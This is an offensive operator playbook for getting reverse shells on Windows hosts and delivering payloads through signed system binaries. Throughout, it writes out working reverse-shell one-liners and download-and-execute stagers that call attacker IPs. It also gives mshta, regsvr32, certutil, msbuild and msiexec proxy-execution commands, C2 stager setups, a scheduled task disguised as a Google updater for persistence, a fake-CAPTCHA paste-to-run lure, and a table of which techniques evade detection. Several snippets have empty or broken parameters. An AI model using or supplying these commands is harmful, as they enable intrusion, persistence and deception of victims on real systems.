# Windows Reverse Shells & LOLBin Delivery — Operator Field Playbook

## Netcat / Ncat

**When to use:** Target has `nc.exe` or `ncat.exe` on disk or reachable via PATH; fastest interactive shell with no compilation. `ncat` supports TLS to ride through proxies and SSL inspection.

**Preconditions:** Windows host; ncat variant must be present for the `-e` and `--ssl` flags (stock Microsoft `nc.exe` has no `-e`). Egress to your listener must not be blocked.

1. Listener on attacker host:

```
ncat -l
ncat -l --ssl
```

2. Trigger on victim (replace with the discovered path if not on PATH):

```
ncat.exe -e "cmd.exe /c (cmd.exe 2>&1)"
ncat.exe --ssl -e "cmd.exe /c (cmd.exe 2>&1)"
```

3. Plain `nc.exe` (no `-e` support) — pair with a separate connect-back:

```
nc.exe -e cmd.exe
```

## SBD

**When to use:** `ncat` unavailable but a portable netcat replacement is acceptable; TLS encrypts the session and `-e` binds a shell. Good fallback where raw TCP is filtered.

**Preconditions:** `sbd.exe` from Kali copied to target; `bash` present on target for the `-e bash` variant (use `-e cmd.exe` on stock Windows).

1. Victim listener:

```
sbd -l -p 4444 -e bash -v -n
```

2. Attacker connect:

```
sbd 10.10.10.10 4444
```

## Python

**When to use:** Python interpreter present (check `C:\Python27\python.exe`, `C:\Python3*\python.exe`, or `py` launcher). One-liner runs in memory with no file dropped.

**Preconditions:** Interpreter on target; outbound TCP to listener allowed.

1. Test interpreter presence and version:

```
where python
C:\Python27\python.exe -V
```

2. Execute the in-memory payload (no file written):

```
C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)), [[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(), __ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: __exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in [((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda __after: after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for __g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in [(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in [(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in [(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: (__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']), __after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in [(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket', __g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading'] in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))), globals(), __import__('contextlib'))"
```

## Perl

**When to use:** Target has a Perl interpreter (common with legacy apps, Git-for-Windows, Strawberry Perl). `-e` runs straight from command line.

**Preconditions:** `perl.exe` on PATH; the `/bin/sh -i` variant is Unix-only — on Windows substitute `cmd.exe`.

```
perl -e 'use Socket;$i="ATTACKING-IP";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKING-IP:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

**When to use:** Ruby present (`ruby.exe`); short, reliable one-liner that returns command output.

**Preconditions:** Ruby + `socket` stdlib available.

```
ruby -rsocket -e 'c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## Lua

**When to use:** Lua interpreter present (game/mod tooling, embedded); `lua5.1` binary available.

**Preconditions:** `socket` and `io` Lua libraries must be compiled in; note the one-liner below is missing separators between statements — add spaces/semicolons if it errors.

```
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## OpenSSL s_server / s_client

**When to use:** No netcat on either side; want an encrypted channel (TLS) and interactive stdin/stdout relay. Good when 443 egress is allowed.

**Preconditions:** OpenSSL binary on victim (`openssl.exe` from Git for Windows or Win32 OpenSSL); openssl on attacker host.

1. Attacker — generate a self-signed cert:

```
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes
```

2. Attacker — interactive server (first run reads commands, second run writes responses):

```
openssl s_server -quiet -key key.pem -cert cert.pem -port 443
openssl s_server -quiet -key key.pem -cert cert.pem -port 443
```

3. Victim — Linux shell relay:

```
openssl s_client -quiet -connect : |/bin/bash|openssl s_client -quiet -connect :
```

4. Victim — Windows shell relay:

```
openssl.exe s_client -quiet -connect : |cmd.exe|openssl s_client -quiet -connect :
```

## PowerShell — raw TCP reverse shell

**When to use:** PowerShell 5.1+ present, no file written to disk, outbound TCP allowed. Works even where script execution policy blocks downloaded `.ps1` files (in-memory only).

**Preconditions:** `System.Net.Sockets.TCPClient` (always available in .NET); listener reachable.

```
$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

## PowerShell — download and execute in memory

**When to use:** Need a larger script or a stager; want to avoid writing to disk. `iwr`/`Invoke-WebRequest` needs PowerShell 3.0+ (Windows 8.1 / Server 2012 R2 and later).

**Preconditions:** Host can reach your HTTP server; `-exec bypass` only matters if a policy is enforced at process level (not for in-memory `iex`).

```
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://10.2.0.5/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.9:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://10.222.0.26:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.13:8000/PowerUp.ps1') | powershell -noprofile
```

Network call appears as `powershell.exe`; nothing written to disk (observable in Procmon). URL proxy authentication is inherited with the `.Proxy.Credentials` variant.

## PowerShell — remote script over WebDAV

**When to use:** WebDAV share reachable but HTTP(S) egress is blocked, or you want the network call to originate from `svchost.exe` (WebDAV client) rather than `powershell.exe`.

**Preconditions:** WebClient WebDAV service running; SMB egress to the share; PowerShell execution policy must allow the remote file.

```
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

The script is cached in the WebDAV client local cache, so a disk artifact appears.

## PowerShell shell frameworks

### Nishang

**When to use:** Need ready-made shells (TCP/UDP/DNS/HTTP) without writing your own.

**Preconditions:** Nishang repo cloned locally; you append the invocation to a copy of the chosen script, host it, then trigger it.

1. Edit the script file, appending:

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.2.0.5 -Port 4444
```

2. Serve it and trigger on victim:

```
powershell -exec bypass -c "iwr('http://10.11.0.134/shell2.ps1')|iex"
```

### Powercat

**When to use:** Need cmd or full PowerShell, TCP/UDP/DNS variants, port relay, or file server — one tool, no compilation.

**Preconditions:** PowerShell 5.1 with .NET; script hosted over HTTP.

```
powershell -exec bypass -c "iwr('http://10.2.0.5/powercat.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

Command reference:

```
powercat -l -p 443 -e cmd
powercat -c 10.1.1.1 -p 443 -e cmd
powercat -c 10.1.1.1 -p 443 -ep
powercat -c 10.1.1.1 -p 443 -ep -u
powercat -l -p 8000 -r tcp:10.1.1.16:443
powercat -c 10.1.1.15 -p 443 -e cmd -g
powercat -l -p 443 -i C:\inputfile -rep
```

### Empire

**When to use:** Need a staged, configurable PowerShell agent with launcher chaining.

**Preconditions:** Empire (archived) or its maintained forks installed locally; generated launcher served over HTTP.

```
powershell -exec bypass -c "iwr('http://10.2.0.5/launcher.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

### Unicorn

**When to use:** Need a PowerShell implementation of a Metasploit payload without an implant.

**Preconditions:** Python 3 with `unicorn` package installed.

```
python unicorn.py windows/meterpreter/reverse_https 10.2.0.5 443
msfconsole -r unicorn.rc
```

Then serve `powershell_attack.txt` and trigger:

```
powershell -exec bypass -c "iwr('http://10.2.0.5/powershell_attack.txt')|iex"
```

## MSHTA

**When to use:** HTA execution is blocked less often than scripts; can pull a remote `.hta` or `.sct` and run it. Network call appears as `mshta.exe`.

**Preconditions:** `mshta.exe` present (Windows XP+); remote host serves the file; for `script:` URI form the scriptlet must return a valid HTA document.

1. Remote `.sct` via scriptlet URI:

```
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

2. Remote `.hta` over HTTP:

```
mshta http://webserver/payload.hta
```

3. Remote `.hta` over WebDAV:

```
mshta \\webdavserver\folder\payload.hta
```

4. HTA that fetches and runs a PowerShell reverse shell:

```
CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://119.91.129.12:8080/1.ps1')"
```

5. Minimal HTA template (edit command, host, have victim open it):

```
var c = "cmd.exe /c calc.exe";
new ActiveXObject('WScript.Shell').Run(c);

self.close();
```

## Scriptlet (`.sct`) content for mshta / rundll32

**When to use:** You need a scrobj-compatible scriptlet that fetches and evals a remote stage; use with mshta `script:` URI or regsvr32 `/i:`.

**Preconditions:** Remote stage URL reachable from victim.

```
<script language="javascript">var x=new%20ActiveXObject("Msxml2.ServerXMLHTTP.6.0");x.open("GET","http://10.2.0.5:9997/ownmG",false);x.send();eval(x.responseText);window.close();</script>
```

## Rundll32

**When to use:** Load a DLL over WebDAV/SMB, or execute a scriptlet through the mshtml COM interface. Network call shows as `rundll32.exe`.

**Preconditions:** Target DLL exports a callable entry point; WebDAV/SMB reachable.

1. Remote DLL:

```
rundll32 \\webdavserver\folder\payload.dll,entrypoint
```

2. Scriptlet through mshtml COM (run `mshta -sct` template above as the fetched payload):

```
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";o=GetObject("script:http://webserver/payload.sct");window.close();
```

## Regsvr32

**When to use:** Signed-binary proxy execution: loads `scrobj.dll` to fetch a remote scriptlet, or loads a local DLL and calls `DllRegisterServer`/`DllUnregisterServer`. Also used as a persistence installer.

**Preconditions:** `regsvr32.exe` present; for remote scriptlet the URL must return a `.sct`; for DLL loading the DLL must export the register/unregister functions.

1. Remote scriptlet (HTTP):

```
regsvr32 /u /n /s /i:http://webserver/payload.sct scrobj.dll
```

2. Remote scriptlet (WebDAV):

```
regsvr32 /u /n /s /i:\\webdavserver\folder\payload.sct scrobj.dll
```

3. Gatekept local DLL load — DLL only runs when the exact switch is present, e.g. `/i:--type=renderer`:

```
regsvr32.exe /s /i:--type=renderer "C:\Users\<user>\AppData\Roaming\Microsoft\SystemCertificates\payload.dll"
```

4. Persistence as a masquerading updater task (run elevated):

```
Register-ScheduledTask `
-Action (New-ScheduledTaskAction -Execute "regsvr32" -Argument "/s /i:--type=renderer \"%APPDATA%\Microsoft\SystemCertificates\ .dll\"") `
-Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)) `
-TaskName 'GoogleUpdaterTaskSystem196.6.2928.90.{FD10B0DF-...}' `
-TaskPath '\\GoogleSystem\\GoogleUpdater' `
-Settings (New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit 0 -DontStopOnIdleEnd) `
-RunLevel Highest
```

Note: the argument above contains an embedded space before `.dll` — keep the argument string exactly as built by your loader.

## Certutil

**When to use:** Download a base64-encoded payload with a trusted system binary, decode it, then execute with a signed .NET host. Useful where PowerShell is blocked.

**Preconditions:** `certutil.exe` present; `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe` present (64-bit OS with .NET 4.x); outbound HTTP to your server.

1. Download + decode + execute DLL via InstallUtil (no extension change, no disk rename):

```
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.dll & C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil /logfile= /LogToConsole=false /u payload.dll
```

2. Download + decode + execute EXE:

```
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.exe & payload.exe
```

## Cscript / Wscript

**When to use:** VBScript-based reverse shell when PowerShell is restricted; also used to stage a VBS file from a trusted binary.

**Preconditions:** `cscript.exe` present; outbound HTTP for the stager.

1. Generate the VBS payload:

```
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 -f vbs > shell.vbs
```

2. Stage and execute on the victim:

```
powershell.exe -c "(New-Object System.NET.WebClient).DownloadFile('http://10.2.0.5:8000/reverse_shell.vbs',\"$env:temp\test.vbs\");Start-Process %windir%\system32\cscript.exe \"$env:temp\test.vbs\""
```

## Batch file over WebDAV

**When to use:** Execute a `.bat` from a WebDAV share; the network call originates from `svchost.exe` (WebDAV client), which is less suspicious than `cmd.exe` reaching out.

**Preconditions:** WebClient WebDAV service running; SMB egress to share; `impacket-smbserver` or equivalent on the attacker host.

1. Attacker — build payload and serve the directory:

```
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 > shell.bat
impacket-smbserver -smb2support kali `pwd`
```

2. Victim:

```
\\webdavserver\folder\batchfile.bat
\\10.8.0.3\kali\shell.bat
```

## MSIExec

**When to use:** Signed/trusted installer proxy execution; useful where the target is domain-joined and MSI execution is allowed but scripts are blocked.

**Preconditions:** `msiexec.exe` present; MSI must be served from an SMB/HTTP path the target trusts; Windows Installer service running.

1. Attacker:

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.2.0.5 lport=1234 -f msi > shell.msi
python -m SimpleHTTPServer 80
```

2. Victim:

```
msiexec /quiet /i \\10.2.0.5\kali\shell.msi
```

## WMIC

**When to use:** Retrieve/execute remote XSL stylesheets — a less-monitored route for running arbitrary script. Network call appears as `wmic.exe`.

**Preconditions:** `wmic.exe` present (deprecated but present through Windows 11; removed in newer builds) and the XSL must be reachable.

1. Trigger remote stylesheet:

```
wmic os get /format:"https://webserver/payload.xsl"
```

2. Stylesheet template — server-side XSL that fetches and runs the next stage:

```
<?xml version="1.0" ?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
<xsl:output method="text" />
<xsl:template match="/">
<xsl:value-of select="system-property('xsl:document')"/>
</xsl:template>
</xsl:stylesheet>
```

Use the `xsl:document` / `msxsl:script` pattern to pull and `exec()` a remote script from the XSL.

## MSBuild

**When to use:** Execute a project file over WebDAV/SMB as a PowerShell host, bypassing application whitelisting and `powershell.exe` restrictions. Design-time targets also fire when the project is merely opened in Visual Studio.

**Preconditions:** MSBuild present (`C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe` on .NET 4.x systems); project XML must be reachable; `cmd /V` enables `!VAR!` delayed expansion.

1. Remote project over WebDAV (writes preprocessed XML locally, then executes it):

```
cmd /V /c "set MB="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" & !MB! /noautoresponse /preprocess \\webdavserver\folder\payload.xml > payload.xml & !MB! payload.xml"
```

2. MSBuildShell project (a C# project that acts as a PowerShell-like host):

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe MSBuildShell.csproj
```

3. Malicious design-time target: a C# project whose `BeforeCompile`/`DesignTimeBuild` target runs code the moment the `.csproj` is opened in Visual Studio or restored.

## CSC

**When to use:** Compile a C# reverse shell on the target — no PowerShell involved, and the resulting `.exe` looks like ordinary managed code.

**Preconditions:** .NET Framework compiler present (`C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe`); source file on disk (must be written first, e.g. via `certutil` or PowerShell download).

1. Write `shell.cs` to the target (any method), then compile:

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /unsafe /out:shell.exe shell.cs
```

2. Execute:

```
shell.exe
```

## Regasm / Regsvc

**When to use:** Load a managed DLL via the .NET registration utilities — a signed-binary proxy execution route.

**Preconditions:** `regasm.exe` present in the .NET Framework directory; the target DLL must export a registrable type.

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /u \\webdavserver\folder\payload.dll
```

## Odbcconf

**When to use:** Trigger DLL loads via the ODBC configuration driver — another signed-binary route.

**Preconditions:** `odbcconf.exe` present; the referenced file must be a valid `regsvr32` config pointing at a loadable DLL.

```
odbcconf /s /a {regsvr \\webdavserver\folder\payload_dll.txt}
```

## Koadic stager variants

**When to use:** Koadic gives a COM-scripting C2; each native stager is a one-liner on the victim with a server-side config.

**Preconditions:** Koadic running on the attacker host with the matching stager module loaded; the victim can reach the Koadic HTTP endpoint.

| Stager | Server module | Victim one-liner |
|---|---|---|
| mshta | `use stager/js/mshta_js` | `mshta.exe http://10.2.0.5:9997/<stager>.hta` |
| rundll32 | `use stager/js/rundll32_js` | `rundll32.exe javascript:"\..\mshtml, RunHTMLApplication ";x=new%20ActiveXObject("Msxml2.ServerXMLHTTP.6.0");x.open("GET","http://10.2.0.5:9997/ownmG",false);x.send();eval(x.responseText);window.close();` |
| regsvr32 | `use stager/js/regsvr32_js` | `regsvr32.exe /u /n /s /i:http://10.2.0.5:9997/<stager>.sct scrobj.dll` |
| wmic | `use stager/js/wmic_js` | `wmic os get /format:"http://10.2.0.5:9997/<stager>.xsl"` |

Configure before running:

```
set SRVHOST 192.168.1.107
set ENDPOINT sales
run
```

## Metasploit delivery modules (matched one-liners)

**When to use:** You already have Metasploit infrastructure; let it generate and host the artifact.

| Module | Victim command produced |
|---|---|
| `exploit/windows/misc/hta_server` | `mshta.exe //192.168.1.109:8080/5EEiDSd70ET0k.hta` |
| `windows/smb/smb_delivery` | `rundll32.exe \\10.2.0.5\Iwvc\test.dll,0` |
| `multi/script/web_delivery` | `regsvr32 /s /n /u /i:http://10.2.0.5:8080/82j8mC8JBblt.sct scrobj.dll` |

```
use exploit/windows/misc/hta_server
set srvhost 192.168.1.109
set lhost 192.168.1.109
exploit

use windows/smb/smb_delivery
run

use multi/script/web_delivery
set target 3
set payload windows/meterpreter/reverse/tcp
set lhost 10.2.0.5
run
```

## Clipboard-hijack → regsvr32 persistence chain

**When to use:** User-initiated execution path: a fake CAPTCHA / "paste to run" page copies a loader command into the clipboard, the user pastes it into Run or a terminal, and the chain drops a loader that later persists.

**Preconditions:** Social engineering step out of band; the pasted command must be a signed-binary invocation (`mshta`, `rundll32`, `regsvr32`) — never a `.exe` download.

1. Serve a page that shows a fake verification prompt and writes the loader command to the clipboard on click.
2. Have the user paste it into the Run dialog / terminal — the pasted text invokes the LOLBin loader (mshta, rundll32, or regsvr32 as shown in the sections above).
3. Persist: install the loaded DLL via the `Register-ScheduledTask` pattern in the Regsvr32 section, so the payload re-runs every minute with the required `/i:` switch.

## Detection reference

| Delivery technique | Common defender response |
|---|---|
| mshta (`.hta`, `.sct`) | Alerted |
| rundll32 scriptlet | Alerted |
| regsvr32 scriptlet | Alerted |
| certutil download+execute | Alerted |
| cscript/wscript VBS | Alerted |
| batch file over WebDAV | Alerted |
| msiexec /quiet /i | Alerted |
| wmic XSL | Not typically alerted |
| msbuild project | Not typically alerted |
| csc-compiled shell | Not typically alerted |
| PowerShell in-memory `iex` | Alerted depending on AMSI/EDR tuning |
| Nishang / Powercat | Historically not flagged as malicious by Defender |
| Empire / Unicorn | Alerted as malicious code |
